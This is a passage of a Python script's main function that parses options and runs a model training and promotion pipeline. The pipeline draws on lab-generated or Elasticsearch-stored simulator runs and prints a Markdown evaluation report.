    parser.add_argument("--report-md", default="", help="Optional path to write Markdown evaluation report")
    parser.add_argument("--manifest", default="", help="Optional simulator run manifest JSON to load from Elasticsearch")
    parser.add_argument("--es-url", default=os.environ.get("TRAPSIG_ES_URL", "http://elasticsearch:9200"))
    parser.add_argument("--runs-per-class", type=int, default=16, help="Number of varied runs per class")
    parser.add_argument("--seed", type=int, default=42, help="Random seed for reproducible runs and split")
    parser.add_argument("--force", action="store_true", help="Promote candidate even if gate comparison rejects")
    args = parser.parse_args(argv)

    models_dir = Path(args.models_dir) if args.models_dir else resolve_models_dir(None)
    if args.report_md:
        report_md: Path | None = Path(args.report_md)
    elif DEFAULT_REPORT_MD.parent.exists() or DEFAULT_REPORT_MD.parent == models_dir:
        report_md = DEFAULT_REPORT_MD
    else:
        report_md = models_dir / "MODEL_REPORT.md"

    runs = None
    data_source = "lab_scenario_generator"
    if args.manifest:
        runs = collect_runs_from_manifest(Path(args.manifest), args.es_url)
        data_source = "lab_simulator_live_runs"

    report = run_training_pipeline(
        models_dir=models_dir,
        report_md_path=report_md,
        runs=runs,
        runs_per_class=args.runs_per_class,
        seed=args.seed,
        data_source=data_source,
        force=args.force,
    )
    print(format_markdown_report(report))
    return 0 if report["promotion"]["promoted"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
